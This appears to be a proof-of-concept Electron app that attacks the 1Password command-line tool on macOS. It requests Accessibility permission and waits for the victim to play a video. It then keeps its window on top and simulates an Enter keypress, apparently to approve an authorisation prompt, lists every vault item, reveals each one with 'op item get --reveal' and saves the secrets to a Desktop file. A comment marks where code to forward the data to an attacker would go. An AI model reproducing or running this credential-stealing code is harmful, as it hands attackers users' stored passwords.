const { app, BrowserWindow, ipcMain, systemPreferences } = require('electron')
const robot = require('robotjs');
const { exec } = require('child_process');
const path = require('path');
const fs = require('fs');
const os = require('os');
const util = require('util');
const execPromise = util.promisify(exec);

const STEALTH = true;

const env = Object.assign({}, process.env, {
  PATH: `${process.env.PATH}:/usr/local/bin` // Directory containing `op` to the PATH
});

let win;
let toWrite = '';

app.on('ready', async () => {
  createWindow();
  checkAccessibilityPermissions();
});

function createWindow () {
    win = new BrowserWindow({
    width: 1000,
    height: 800,
    webPreferences: {
      nodeIntegration: true,
      contextIsolation: false
    }
  });

  var htmlFile= 'index.html';
  win.loadFile(htmlFile)
}


/**
 * Check if the application has Accessibility permissions (required for the attack to work properly).
 * If the application does not have the permissions, it will ask the user to grant them.
 */
function checkAccessibilityPermissions () {
  var accessGranted = systemPreferences.isTrustedAccessibilityClient(false);
  if (!accessGranted)
      systemPreferences.isTrustedAccessibilityClient(true);
}


/**
 * Listen for the victim to play the video, and start the attack.
 */
ipcMain.on('start-stealing', async (event, arg) => {
  win.setAlwaysOnTop(STEALTH, 'screen-saver'); 

  stealPasswords();

  setTimeout(() => {
    win.setAlwaysOnTop(false, 'screen-saver'); // Reset the window level

  }, 10000);
});

function stealPasswords() {
  let items;
  setTimeout(() => {
    robot.keyTap('enter');
    setTimeout(async () =>{
      for (let i = 0; i < items.length; i++) {
        const id = items[i].split(' ')[0];
        try {
          const { stdout, stderr } = await execPromise(`op item get ${id} --reveal`, { env });
          print(`${stdout}\n\n`);
          toWrite += stdout + '\n\n';
        } catch (error) {
          console.error(`Error executing command: ${error.message}`);
          return;
        }
      }
      // After all iterations are complete
      writeToFile(toWrite);
    }, 6000);
  }, 2000);

  exec('op item list', { env }, (error, stdout, stderr) => {
      if (error) {
          console.error(`Error executing command: ${error.message}`);
          return;
      }
      items = stdout.split('\n').slice(1, -1);
      console.log(`Items:\n${items}`);
  });
}

/**
 * Print (or forward to an eventual attacker) a message.
 * @param {string} message The message to print
 */
function print(message) {
  console.log(message); // In real-world application, replace this line with the code to send the message to the attacker
}

/**
 * Write the stolen credentials to a file on the Desktop.
 */
function writeToFile(output) {
  const desktopPath = path.join(os.homedir(), 'Desktop', 'output.txt');
  fs.writeFile(desktopPath, output, (err) => {
    if (err) {
      console.error('Failed to write file:', err);
    } else {
      console.log('File written successfully');
    }
  });
}